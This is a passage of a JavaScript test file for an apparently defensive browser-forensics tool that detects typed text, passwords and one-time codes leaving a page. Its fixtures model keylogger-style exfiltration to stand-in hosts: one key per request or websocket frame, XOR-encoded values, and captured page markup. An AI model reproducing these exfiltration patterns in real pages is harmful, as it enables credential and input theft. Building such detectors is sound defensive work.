  assert.deepEqual(typed(c).map((x) => x[1]).filter((v) => /words [12]$/.test(v)).sort(), ['first words 1', 'second words 2']);
}
console.log('case-model keys without an input event ok');
// Keys of a sensitive field (withheld) that no input event followed are stated as a fact; what the recorder did with them is read from the capture policy
{ const iso = (ms) => new Date(Date.UTC(2026, 11, 7, 10, 0, 0) + ms).toISOString(); let n = 0;
  const key = (t, extra) => Object.assign({ event_id: 'WK' + (++n), event_sequence: n, type: 'keydown', timestamp_utc: iso(t), tab_id: 'TAB-1', page_url: 'https://login.example/', is_trusted: true, key: '[REDACTED]', code: '[REDACTED]', modifiers: {}, target: { tag: 'INPUT', accessible_name: 'Password', attributes: { name: 'password' } } }, extra || {});
  const obs = (list) => { const evs = [{ event_id: 'S', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }].concat(list); const mm = model.buildCaseModel({ manifest: { case_id: 'WK' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'sensitive-keys-no-input'); };
  const keys = []; for (let i = 0; i < 9; i++) keys.push(key(100 + i * 120));
  // an older case: the fact, and that the case does not say the keys were compared
  const o1 = obs(keys); assert.equal(o1.length, 1); assert.equal(o1[0].weight, 'info'); assert.ok(o1[0].title.includes('Password') && /gave no input event/.test(o1[0].title)); assert.equal(o1[0].title, 'Keys pressed in “Password” gave no input event'); assert.match(o1[0].detail, /^None of the 9 keys pressed in this field was followed by an input event, so the field reported no value for them/); assert.match(o1[0].detail, /not known from this case/);
  // a case whose policy says such keys are followed: no finding, then one finding
  const pol = { event_id: 'P', event_sequence: 1, type: 'capture-policy', timestamp_utc: iso(1), keys_without_input_followed: true };
  const o2 = obs([pol].concat(keys)); assert.match(o2[0].detail, /no finding on this tab names them/);
  const o3 = obs([pol].concat(keys, [{ event_id: 'F1', event_sequence: 900, type: 'typed-secret-sent', timestamp_utc: iso(3000), tab_id: 'TAB-1', field_label: 'Password (keys that gave no input event)', key_run: true, value_length: 9, matched_chars: 9, whole_value: true, host: 'collect.other.test', where: 'in the body', encoding: 'as written' }])); assert.match(o3[0].detail, /1 finding on this tab names such keys/);
  // keys a field reported (a trusted input event follows each), a code box, shortcut keys and fewer than four keys give nothing; an input event a script dispatched does not count as the field reporting
  const withInput = (trusted) => { const l = []; keys.forEach((k, i) => { l.push(k); l.push({ event_id: 'WI' + i + trusted, event_sequence: 500 + i, type: 'input', timestamp_utc: iso(105 + i * 120), tab_id: 'TAB-1', page_url: 'https://login.example/', is_trusted: trusted, target: { accessible_name: 'Password' }, field: { type: 'password', sensitive: true, value_length: i + 1 } }); }); return l; };
  assert.equal(obs(withInput(true)).length, 0); assert.equal(obs(withInput(false)).length, 1);
  // keys past what the field took (as past a length limit): counted against all the keys pressed there; and keys on an element that is not a field
  { const more = []; for (let i = 0; i < 5; i++) more.push(key(2000 + i * 120)); const o4 = obs(withInput(true).concat(more)); assert.equal(o4.length, 1); assert.match(o4[0].title, /^5 of the 14 keys pressed in /); assert.match(o4[0].detail, /the others were, and the field reported its value/);
    const o5 = obs(keys.map((k) => Object.assign({}, k, { target: { tag: 'DIV', accessible_name: 'Cookie banner' } }))); assert.equal(o5.length, 1); assert.ok(o5[0].title.includes('pressed on') && o5[0].title.includes('(a div element, not a text field)')); assert.match(o5[0].detail, /with this element in focus/); }
  assert.equal(obs(keys.map((k) => Object.assign({}, k, { code_box: { group_id: 'g', index: 0, size: 6 } }))).length, 0); assert.equal(obs(keys.map((k) => Object.assign({}, k, { modifiers: { ctrl: true } }))).length, 0); assert.equal(obs(keys.slice(0, 3)).length, 0); }
console.log('case-model withheld keys without an input event ok');
// A code in boxes found one character per request is said to have left that way, not as a whole; with a whole-code finding beside it, both are said
{ const iso = (ms) => new Date(Date.UTC(2026, 11, 7, 12, 0, 0) + ms).toISOString(); const f = (id, extra) => Object.assign({ event_id: id, event_sequence: Number(id.slice(1)), type: 'typed-secret-sent', timestamp_utc: iso(Number(id.slice(1)) * 100), tab_id: 'TAB-1', field_label: 'a code in 6 boxes', value_length: 6, matched_chars: 6, whole_value: true, code_boxes: 6, boxes_entered_by_input: 6, host: 'kl.other.test', page_host: 'bank.example', same_site: false, where: 'in the address', before_submit: true }, extra);
  const obs = (list) => { const evs = [{ event_id: 'S', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }].concat(list); const mm = model.buildCaseModel({ manifest: { case_id: 'PB' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'code-boxes-sent'); };
  const per = f('F5', { per_box: true, encoding: 'one box per request, as the value of "c"' }); const whole = f('F7', { encoding: 'the boxes joined, as the value of "otp"', where: 'in the body' });
  const o1 = obs([per]); assert.equal(o1.length, 1); assert.equal(o1[0].weight, 'high'); assert.match(o1[0].detail, /The code left one character per request: each box's character was carried alone by its own request/); assert.ok(!/carried the whole code/.test(o1[0].detail), o1[0].detail);
  const o2 = obs([per, whole]); assert.equal(o2.length, 1); assert.match(o2[0].detail, /1 request\(s\) carried the whole code: the boxes joined, as the value of "otp"/); assert.match(o2[0].detail, /The code also left one character per request/);
  const o3 = obs([whole]); assert.match(o3[0].detail, /1 request\(s\) carried the whole code/); assert.ok(!/one character per request/.test(o3[0].detail)); }
console.log('case-model code boxes one character per request ok');
// Page-markup-sent (the page's own markup found in a payload while recording) is listed as page content sent: once per request, not again for a request already listed as page HTML, notable to another site and info to the page's own
{ const iso = (ms) => new Date(Date.UTC(2026, 11, 7, 13, 0, 0) + ms).toISOString(); const big = '<!doctype html><html><head><title>x</title></head><body>' + '<p class="line">a paragraph of the page</p>'.repeat(80) + '</body></html>';
  const req = (id, host, body, ms) => ({ event_id: id, event_sequence: ms, type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: 'https://bank.example/confirm', request_id: id, method: 'POST', url: 'https://' + host + '/s/' + id, has_post_data: true, post_data: body });
  const mk = (id, ref, host, other, ms) => ({ event_id: id, event_sequence: ms, type: 'page-markup-sent', timestamp_utc: iso(ms), tab_id: 'TAB-1', host: host, url: 'https://' + host + '/s/' + ref, where: 'in the body', encoding: 'inside a JSON string (its escapes undone)', matched_windows: 20, approx_chars: 672, page_markup_length: 5000, snapshot_reason: 'load', page_host: 'bank.example', other_site: other, ref_event_id: ref, occurrence: 1 });
  const evs = [{ event_id: 'S', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }, req('R1', 'collect.other.test', '{"part":"<div class=..."}', 100), mk('M1', 'R1', 'collect.other.test', true, 110), req('R2', 'collect.other.test', '{"part":"...</div>"}', 200), mk('M2', 'R2', 'collect.other.test', true, 210), req('R3', 'bank.example', '{"draft":"<p>..."}', 300), mk('M3', 'R3', 'bank.example', false, 310), req('R4', 'collect.other.test', big, 400), mk('M4', 'R4', 'collect.other.test', true, 410)];
  const mm = model.buildCaseModel({ manifest: { case_id: 'MK' }, events: evs, artifacts: [] }); const es = mm.events || evs; const pcs = model.deriveCaptureChannels(mm, es).page_content_sent;
  assert.deepEqual(pcs.map((p) => [p.kind, p.host, es[p.event_index].event_id]).sort(), [['html', 'collect.other.test', 'R4'], ['markup', 'bank.example', 'R3'], ['markup', 'collect.other.test', 'R1'], ['markup', 'collect.other.test', 'R2']], 'the whole document is listed once, as page HTML');
  const ob = model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'page-content-sent'); const other = ob.find((o) => /Markup of the page/.test(o.title) && /collect\.other\.test/.test(o.title)); const own = ob.find((o) => /Markup of the page/.test(o.title) && /bank\.example/.test(o.title));
  assert.ok(other && other.weight === 'notable' && /a different site from the page/.test(other.title) && /^2 request bodies/.test(other.detail) && /Matched while recording/.test(other.detail), JSON.stringify(other)); assert.ok(own && own.weight === 'info' && /the page's own site/.test(own.title), JSON.stringify(own)); }
console.log('case-model page markup sent ok');
// Keys sent one per request are found by when each request was sent (wall_time), though the journal has them many seconds later and after other requests
{ const t0 = Date.UTC(2026, 11, 7, 14, 0, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); const TEXT = 'fwr busy page 7q2x'; const mk = (withWall) => { const evs = [{ event_id: 'S', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }]; let n = 0;
    for (let i = 0; i < TEXT.length; i++) { const t = 3000 + i * 140; evs.push({ event_id: 'K' + i, event_sequence: ++n, type: 'keydown', timestamp_utc: iso(t), tab_id: 'TAB-1', page_url: 'https://busy.example/', is_trusted: true, key: TEXT[i], modifiers: {}, target: { tag: 'INPUT', accessible_name: 'Query', attributes: { name: 'q', type: 'text' } } }); evs.push({ event_id: 'I' + i, event_sequence: ++n, type: 'input', timestamp_utc: iso(t + 2), tab_id: 'TAB-1', page_url: 'https://busy.example/', is_trusted: true, target: { tag: 'INPUT', accessible_name: 'Query' }, field: { name: 'q', type: 'text', sensitive: false, value: TEXT.slice(0, i + 1), value_length: i + 1 } });
      evs.push(Object.assign({ event_id: 'Q' + i, event_sequence: ++n, type: 'network-request', timestamp_utc: iso(t + 9000 + i * 700), tab_id: 'TAB-1', page_url: 'https://busy.example/', request_id: 'q' + i, method: 'GET', resource_type: 'Image', url: 'https://kl.other.test/k?c=' + encodeURIComponent(TEXT[i]) + '&n=' + (i + 1) }, withWall ? { wall_time: (t0 + t + 10) / 1000 } : {})); }
    evs.sort((a, b) => Date.parse(a.timestamp_utc) - Date.parse(b.timestamp_utc)); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'BZ' }, events: evs, artifacts: [] }); return model.deriveCaptureChannels(mm, mm.events || evs).keys_one_by_one.filter((x) => x.host === 'kl.other.test'); };
  const a = mk(true); assert.ok(a.length === 1 && a[0].keys >= TEXT.length - 1, 'journaled 9 to 21 s late, found by the time of sending: ' + JSON.stringify(a.map((x) => x.keys))); assert.equal(mk(false).length, 0, 'with no time of sending the journal time is used, as before');
  // The key events themselves journaled late (a page too busy to hand them over), each carrying the page's own clock
  const late = (withClock) => { const evs = [{ event_id: 'S', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }, Object.assign({ event_id: 'L', type: 'page-load', timestamp_utc: iso(1010), tab_id: 'TAB-1', page_url: 'https://busy.example/', frame: 'top', origin: 'https://busy.example' }, withClock ? { elapsed_ms: 10 } : {})];
    for (let i = 0; i < TEXT.length; i++) { const t = 3000 + i * 140; const slow = i * 300; /* handed over later and later: up to 5 s */ evs.push(Object.assign({ event_id: 'K' + i, type: 'keydown', timestamp_utc: iso(t + slow), tab_id: 'TAB-1', page_url: 'https://busy.example/', frame: 'top', origin: 'https://busy.example', is_trusted: true, key: TEXT[i], modifiers: {}, target: { tag: 'INPUT', accessible_name: 'Query', attributes: { name: 'q', type: 'text' } } }, withClock ? { elapsed_ms: t - 1000 } : {})); evs.push(Object.assign({ event_id: 'I' + i, type: 'input', timestamp_utc: iso(t + slow + 2), tab_id: 'TAB-1', page_url: 'https://busy.example/', frame: 'top', origin: 'https://busy.example', is_trusted: true, target: { tag: 'INPUT', accessible_name: 'Query' }, field: { name: 'q', type: 'text', sensitive: false, value: TEXT.slice(0, i + 1), value_length: i + 1 } }, withClock ? { elapsed_ms: t - 998 } : {}));
      evs.push({ event_id: 'Q' + i, type: 'network-request', timestamp_utc: iso(t + 400), wall_time: (t0 + t + 10) / 1000, tab_id: 'TAB-1', page_url: 'https://busy.example/', request_id: 'q' + i, method: 'GET', resource_type: 'Image', url: 'https://kl.other.test/k?c=' + encodeURIComponent(TEXT[i]) + '&n=' + (i + 1) }); }
    evs.sort((x, y) => Date.parse(x.timestamp_utc) - Date.parse(y.timestamp_utc)); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'PC' }, events: evs, artifacts: [] }); const es = mm.events || evs; return { one: model.deriveCaptureChannels(mm, es).keys_one_by_one.filter((x) => x.host === 'kl.other.test'), es }; };
  const pc = late(true); assert.ok(pc.one.length === 1 && pc.one[0].keys >= TEXT.length - 1, 'keys handed over up to 5 s late are timed by the page clock: ' + JSON.stringify(pc.one.map((x) => x.keys))); assert.ok(pc.es.filter((e) => e.type === 'keydown').every((e) => e._page_ms <= e._ms), 'a key is never timed later than it was journaled');
  const noClock = late(false); assert.ok(!noClock.one.length || noClock.one[0].keys < TEXT.length - 4, 'without the page clock the late keys are timed by the journal, as before: ' + JSON.stringify(noClock.one.map((x) => x.keys))); }
console.log('case-model keys on a busy page ok');
// A request journaled by the network layer as having no DevTools event, and later from DevTools (the recorder was behind), is one request: not listed as a request without a DevTools record, counted once in the data flows, and said to have been journaled twice
{ const t0 = Date.UTC(2026, 11, 7, 15, 0, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); const MAIL = 'someone.typed@example.test';
  const input = { event_id: 'I1', type: 'input', timestamp_utc: iso(1000), tab_id: 'TAB-1', page_url: 'https://shop.example/', is_trusted: true, target: { tag: 'INPUT', accessible_name: 'Email' }, field: { name: 'email', type: 'email', sensitive: false, value: MAIL, value_length: MAIL.length } };
  const bs = (id, n, journaled, sentAt, tab) => ({ event_id: id, type: 'network-request', timestamp_utc: iso(journaled), tab_id: tab === undefined ? 'TAB-1' : tab, page_url: 'https://shop.example/', source_id: 'session.webrequest', request_id: 'wr-' + n, url: 'https://collect.other.test/c?n=' + n, method: 'POST', resource_type: 'xhr', referrer: 'https://shop.example/', has_post_data: true, post_data: 'email=' + encodeURIComponent(MAIL), post_data_bytes: 40, sent_utc: iso(sentAt) });
  const dt = (id, n, journaled, sentAt) => ({ event_id: id, type: 'network-request', timestamp_utc: iso(journaled), tab_id: 'TAB-1', page_url: 'https://shop.example/', source_id: 'cdp.network', request_id: 'r' + n, url: 'https://collect.other.test/c?n=' + n, method: 'POST', resource_type: 'XHR', has_post_data: true, post_data: 'email=' + encodeURIComponent(MAIL), wall_time: (t0 + sentAt) / 1000 });
  const run = (list) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }, input].concat(list); evs.sort((x, y) => Date.parse(x.timestamp_utc) - Date.parse(y.timestamp_utc)); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'TW' }, events: evs, artifacts: [] }); const es = mm.events || evs; const ob = model.deriveObservations(mm, es, model.extractIndicators(mm, es)); return { twice: ob.filter((o) => o.id === 'request-journaled-twice'), none: ob.filter((o) => o.id === 'request-without-devtools-event'), flows: model.deriveDataFlows(mm, es).flows.filter((r) => r.source.kind === 'typed' && r.host === 'collect.other.test') }; };
  // the network layer's record at 22 s, the DevTools event for the same request at 40 s (sent at 2 s): one request
  const a = run([bs('B1', 1, 22000, 2000), dt('D1', 1, 40000, 2010)]); assert.equal(a.twice.length, 1); assert.equal(a.twice[0].weight, 'info'); assert.match(a.twice[0].title, /^1 request was journaled twice/); assert.match(a.twice[0].detail, /up to 38 s after/); assert.equal(a.none.length, 0, 'not listed as a request with no DevTools record');
  const alone = run([dt('D1', 1, 2100, 2010)]); assert.equal(a.flows.reduce((n, r) => n + (r.count || 1), 0), alone.flows.reduce((n, r) => n + (r.count || 1), 0), 'the typed text is counted as sent once, as when DevTools alone reported it');
  // a network-layer record with no DevTools event for that address, one for another tab, and one sent a minute apart are not pairs
  const b = run([bs('B2', 2, 22000, 2000)]); assert.equal(b.twice.length, 0); assert.equal(b.none.length, 1);
  const c = run([bs('B3', 3, 22000, 2000, 'TAB-2'), dt('D3', 3, 40000, 2010)]); assert.equal(c.twice.length, 0); assert.equal(c.none.length, 1);
  const d = run([bs('B4', 4, 22000, 2000), dt('D4', 4, 70000, 62000)]); assert.equal(d.twice.length, 0); assert.equal(d.none.length, 1);
  // DevTools reported the request on time and the network layer later recorded another request to the same address: two requests, not a pair
  const f = run([dt('D7', 7, 2100, 2010), bs('B7', 7, 22000, 2300)]); assert.equal(f.twice.length, 0, 'a DevTools event journaled before the network layer\'s record had already been counted'); assert.equal(f.none.length, 1);
  // two requests to one address, one DevTools event: one pair, one left without
  const e = run([bs('B5', 5, 22000, 2000), bs('B6', 5, 22500, 2500), dt('D5', 5, 40000, 2490)]); assert.equal(e.twice.length, 1); assert.match(e.twice[0].title, /^1 request was/); assert.equal(e.none.length, 1); }
console.log('case-model requests journaled twice ok');
// Keys sent one per socket frame are found by when each frame was sent (wall_time), though the journal has the frames seconds later
{ const t0 = Date.UTC(2026, 11, 8, 9, 0, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); const TEXT = 'fwr socket keys 7q2x'; const mk = (withWall) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }, { event_id: 'O', type: 'websocket-open', timestamp_utc: iso(500), tab_id: 'TAB-1', page_url: 'https://chat.example/', url: 'wss://kl.other.test/s' }];
    for (let i = 0; i < TEXT.length; i++) { const t = 3000 + i * 140; evs.push({ event_id: 'K' + i, type: 'keydown', timestamp_utc: iso(t), tab_id: 'TAB-1', page_url: 'https://chat.example/', is_trusted: true, key: TEXT[i], modifiers: {}, target: { tag: 'INPUT', accessible_name: 'Message', attributes: { name: 'm', type: 'text' } } }); evs.push({ event_id: 'I' + i, type: 'input', timestamp_utc: iso(t + 2), tab_id: 'TAB-1', page_url: 'https://chat.example/', is_trusted: true, target: { tag: 'INPUT', accessible_name: 'Message' }, field: { name: 'm', type: 'text', sensitive: false, value: TEXT.slice(0, i + 1), value_length: i + 1 } });
      evs.push(Object.assign({ event_id: 'F' + i, type: 'websocket-frame-sent', timestamp_utc: iso(t + 7000 + i * 500), tab_id: 'TAB-1', page_url: 'https://chat.example/', request_id: 'ws1', url: 'wss://kl.other.test/s', opcode: 1, payload_encoding: 'utf8-text', payload_length: 9, payload: JSON.stringify({ k: TEXT[i] }) }, withWall ? { wall_time: (t0 + t + 8) / 1000 } : {})); }
    evs.sort((a, b) => Date.parse(a.timestamp_utc) - Date.parse(b.timestamp_utc)); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'WS' }, events: evs, artifacts: [] }); return model.deriveCaptureChannels(mm, mm.events || evs).keys_one_by_one.filter((x) => x.host === 'kl.other.test'); };
  const a = mk(true); assert.ok(a.length === 1 && a[0].keys >= TEXT.length - 1, 'frames journaled 7 to 17 s late, found by the time of sending: ' + JSON.stringify(a.map((x) => x.keys))); assert.equal(mk(false).length, 0, 'a frame with no time of sending is timed by the journal, as before'); }
console.log('case-model keys over a socket, timed by sending ok');
// A value whose separators were swapped at a regular spacing is not "XOR with a repeating key" (most of such a key would be zero); a key with no zero byte still is; and a typed value sent form-encoded (a space as +) is found as that
{ assert.equal(model.xorIn('Fwr test quer', 'https://www.kraken.example/prices?search=Fwr+test+query+7Q2'), null, 'spaces written as +, five apart');
  assert.equal(model.xorIn('ab-cd-ef-gh-ij-kl', 'x=ab_cd_ef_gh_ij_kl'), null, 'dashes written as underscores, three apart'); assert.equal(model.xorIn('pass word here 1', '{"v":"pass_word_here_1"}'), null);
  const xor = (v, key) => v.split('').map((ch, i) => String.fromCharCode(ch.charCodeAt(0) ^ key.charCodeAt(i % key.length))).join(''); const V = 'Typed.Value-42 here';
  assert.match(model.xorIn(V, 'd=' + Buffer.from(xor(V, 'k3y'), 'latin1').toString('base64')) || '', /XOR with a repeating 3-byte key/, 'a real key is still found'); assert.match(model.xorIn(V, 'd=' + Buffer.from(xor(V, 'Z'), 'latin1').toString('base64')) || '', /repeating 1-byte key/);
  assert.match(model.xorIn(V, 'd=' + Buffer.from(xor(V, 'ab' + String.fromCharCode(0) + 'cdefg'), 'latin1').toString('base64')) || '', /repeating 8-byte key/, 'one zero byte in eight is allowed');
  const t0 = Date.UTC(2026, 11, 8, 10, 0, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); const Q = 'Fwr test query 7Q2';
  const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }, { event_id: 'I1', type: 'input', timestamp_utc: iso(1000), tab_id: 'TAB-1', page_url: 'https://shop.example/', is_trusted: true, target: { tag: 'INPUT', accessible_name: 'Search' }, field: { name: 'q', type: 'search', sensitive: false, value: Q, value_length: Q.length } },
    { event_id: 'R1', type: 'network-request', timestamp_utc: iso(2000), tab_id: 'TAB-1', page_url: 'https://shop.example/', request_id: 'r1', method: 'GET', url: 'https://api.shop.example/items?page=1', request_headers: { Referer: 'https://shop.example/prices?search=Fwr+test+query+7Q2' } },
    { event_id: 'R2', type: 'network-request', timestamp_utc: iso(2100), tab_id: 'TAB-1', page_url: 'https://shop.example/', request_id: 'r2', method: 'POST', url: 'https://collect.other.test/e', has_post_data: true, post_data: JSON.stringify({ locationSearch: '?search=Fwr+test+query+7Q2' }) }];
  evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'FE' }, events: evs, artifacts: [] }); const fl = model.deriveDataFlows(mm, mm.events || evs).flows.filter((r) => r.source.kind === 'typed');
  assert.ok(fl.length >= 2 && fl.every((r) => !/XOR/.test(r.encoding)), JSON.stringify(fl.map((r) => [r.host, r.where, r.encoding]))); assert.ok(fl.some((r) => r.host === 'collect.other.test' && /form-encoded \(a space written as \+\)/.test(r.encoding) && r.source.value === Q), 'the whole value, form-encoded, in the body sent to the other site'); assert.ok(fl.some((r) => r.host === 'api.shop.example' && /Referer/.test(r.where) && /form-encoded/.test(r.encoding))); }
console.log('case-model XOR keys and form-encoded values ok');
// Typed text sent with its letter case changed. A search box's suggestions are asked for in lower case (ticketmaster.com,
// asos.com and imdb.com did: the typed "Fwr test query 7Q2" went out as fwr+test+query+7q2, and as a path segment fwr%20test%20query%207q2.json):
// the text was matched as written only, so nothing tied what was typed to those requests.
{ const t0 = Date.UTC(2026, 11, 8, 9, 0, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); const Q = 'Fwr test query 7Q2'; const lo = Q.toLowerCase(); const up = Q.toUpperCase();
  const req = (id, ms, host, rest, body) => ({ event_id: id, type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: 'https://shop.example/', request_id: id, method: body ? 'POST' : 'GET', url: 'https://' + host + rest, has_post_data: Boolean(body), post_data: body || undefined });
  const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) },
    { event_id: 'I0', type: 'input', timestamp_utc: iso(500), tab_id: 'TAB-1', page_url: 'https://shop.example/', is_trusted: true, target: { tag: 'INPUT', accessible_name: 'Search' }, field: { name: 'q', type: 'search', sensitive: false, value: 'The', value_length: 3 } },
    { event_id: 'I1', type: 'input', timestamp_utc: iso(1000), tab_id: 'TAB-1', page_url: 'https://shop.example/', is_trusted: true, target: { tag: 'INPUT', accessible_name: 'Search' }, field: { name: 'q', type: 'search', sensitive: false, value: Q, value_length: Q.length } },
    req('A', 2000, 'suggest.a.test', '/v2/suggestions?store=COM&q=' + lo.split(' ').join('+') + '&limit=10'),
    req('B', 2100, 'suggest.b.test', '/suggestion/x/' + encodeURIComponent(lo) + '.json?includeVideos=1'),
    req('C', 2200, 'suggest.c.test', '/api/city', JSON.stringify({ city: lo, n: 3 })),
    req('D', 2300, 'suggest.d.test', '/find?code=' + encodeURIComponent(up)),
    req('E', 2400, 'suggest.e.test', '/find', 'term=Fwr Test Query 7q2'),
    req('F', 2500, 'other.f.test', '/log', JSON.stringify({ text: 'the fwr test and a query of another kind 7q2' })),
    req('G', 2600, 'exact.g.test', '/find?q=' + encodeURIComponent(Q))];
  evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'LC' }, events: evs, artifacts: [] }); const fl = model.deriveDataFlows(mm, mm.events || evs).flows.filter((r) => r.source.kind === 'typed'); const by = (h) => fl.filter((r) => r.host === h); const show = JSON.stringify(fl.map((r) => [r.host, r.where, r.encoding, r.source.value]));
  assert.ok(by('suggest.a.test').length === 1 && by('suggest.a.test')[0].encoding === 'in lower case, form-encoded (a space written as +)' && by('suggest.a.test')[0].source.value === Q, 'lower case with + for a space, in the address: ' + show);
  assert.ok(by('suggest.b.test').some((r) => r.encoding === 'in lower case' && r.where === 'in a path segment of the address'), 'lower case as a path segment: ' + show);
  assert.ok(by('suggest.c.test').length === 1 && by('suggest.c.test')[0].encoding === 'in lower case' && /body/.test(by('suggest.c.test')[0].where), 'lower case in a JSON body: ' + show);
  assert.ok(by('suggest.d.test').length === 1 && by('suggest.d.test')[0].encoding === 'in upper case, URL-encoded', 'upper case, URL-encoded: ' + show);
  assert.ok(by('suggest.e.test').length === 1 && by('suggest.e.test')[0].encoding === 'with its letter case changed', 'another change of case: ' + show);
  assert.equal(by('other.f.test').length, 0, 'other text holding the same words is not the typed text, and three typed letters are not found in lower case: ' + show);
  assert.ok(by('exact.g.test').length === 1 && by('exact.g.test')[0].encoding === 'URL-encoded', 'text sent as typed is still said to be as typed: ' + show);
  assert.ok(fl.every((r) => r.source.value !== 'The'), 'a short typed value is matched as written only: ' + show); }
console.log('case-model typed text with its letter case changed ok');
// The decoded body of a request that was journaled twice is read once: the decoded copy that cites the network
// layer's record is not a second sending
{ const t0 = Date.UTC(2026, 11, 8, 9, 30, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); const MAIL = 'someone.typed@example.test';
  const input = { event_id: 'I1', type: 'input', timestamp_utc: iso(1000), tab_id: 'TAB-1', page_url: 'https://shop.example/', is_trusted: true, target: { tag: 'INPUT', accessible_name: 'Email' }, field: { name: 'email', type: 'email', sensitive: false, value: MAIL, value_length: MAIL.length } };
  const base = { type: 'network-request', tab_id: 'TAB-1', page_url: 'https://shop.example/', url: 'https://collect.other.test/c', method: 'POST', has_post_data: true, post_data_base64: 'H4sIAAAA' };
  const dec = (id, ms, raw) => ({ event_id: id, type: 'network-body-decoded', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: 'https://shop.example/', url: 'https://collect.other.test/c', raw_event_id: raw, decoded: true, format: 'gzip', decoded_text: JSON.stringify({ events: [{ type: 'input', text: MAIL }] }) });
  const run = (twice) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }, input].concat(twice ? [Object.assign({ event_id: 'B1', timestamp_utc: iso(22000), source_id: 'session.webrequest', request_id: 'wr-1', sent_utc: iso(2000) }, base), dec('BD', 22010, 'B1')] : [], [Object.assign({ event_id: 'D1', timestamp_utc: iso(40000), source_id: 'cdp.network', request_id: 'r1', wall_time: (t0 + 2010) / 1000 }, base), dec('DD', 40010, 'D1')]);
    evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'TD' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveDataFlows(mm, es).flows.filter((r) => r.source.kind === 'typed' && r.host === 'collect.other.test'); };
  const one = run(false); const two = run(true); assert.ok(one.length === 1 && one[0].count === 1, JSON.stringify(one.map((r) => [r.where, r.encoding, r.count])));
  assert.ok(two.length === 1 && two[0].count === 1, 'the decoded body of a twice-journaled request is counted once: ' + JSON.stringify(two.map((r) => [r.where, r.encoding, r.count]))); }
console.log('case-model decoded body of a twice-journaled request ok');
// A page tree whose element names are fields set apart by control characters (Dynatrace's session replay, Snappy-compressed,
// seen on ulta.com: 1<02>html<02><06>lang<02>en-US<11>... , each node its number, element name, attributes and parent). Not JSON, not
// upper case and not HTML, so no rule knew it. Eight different element names and 150 fields or more, as for names under a JSON key.
{ const t0 = Date.UTC(2026, 11, 8, 13, 0, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); const C = (n) => String.fromCharCode(n);
  const tree = (names, count) => { let s = '1' + C(2) + 'html' + C(2) + C(6) + 'lang' + C(2) + 'en-US' + C(0x11) + C(0x14) + C(1); for (let i = 0; i < count; i++) s += (i + 2) + C(2) + names[i % names.length] + C(2) + C(6) + 'class' + C(2) + 'row row-' + (i % 7) + ' and some more of a class name' + C(0x11) + (i + 1) + C(1) + (1000 + i) + C(2) + '#text' + C(2) + C(5) + 'Account line ' + i + ' with ordinary page text' + C(0x11) + (i + 2) + C(1); return s; };
  const NAMES = ['html', 'head', 'body', 'div', 'span', 'ul', 'li', 'form', 'label', 'input', 'button', 'section'];
  const run = (text, strings) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) },
      { event_id: 'R1', type: 'network-request', timestamp_utc: iso(2000), tab_id: 'TAB-1', page_url: 'https://shop.example/', request_id: 'r1', method: 'POST', url: 'https://bf.replay.other.test/bf?type=js3', has_post_data: true, post_data_base64: 'MywxNzk2', request_headers: { 'content-type': 'application/octet-stream' } },
      { event_id: 'D1', type: 'network-body-decoded', timestamp_utc: iso(2010), tab_id: 'TAB-1', page_url: 'https://shop.example/', url: 'https://bf.replay.other.test/bf?type=js3', raw_event_id: 'R1', decoded: true, format: 'snappy', found_at: 'after text', compressed_offset: 59, decoded_is_text: !strings, decoded_strings: strings || undefined, decoded_text: strings ? text.split(/[\u0000-\u001f]+/).filter((x) => x.length >= 3).join('\n') : text }];
    evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'SN' }, events: evs, artifacts: [] }); const es = mm.events || evs; return { pc: model.deriveCaptureChannels(mm, es).page_content_sent, ob: model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'page-content-sent') }; };
  for (const strings of [false, true]) { const a = run(tree(NAMES, 400), strings); assert.ok(a.pc.length === 1 && a.pc[0].kind === 'element-names' && a.pc[0].separated === true && a.pc[0].host === 'bf.replay.other.test', 'a tree of separated fields is page content' + (strings ? ' (read by its strings)' : '') + ': ' + JSON.stringify(a.pc.map((p) => [p.kind, p.host, p.separated])));
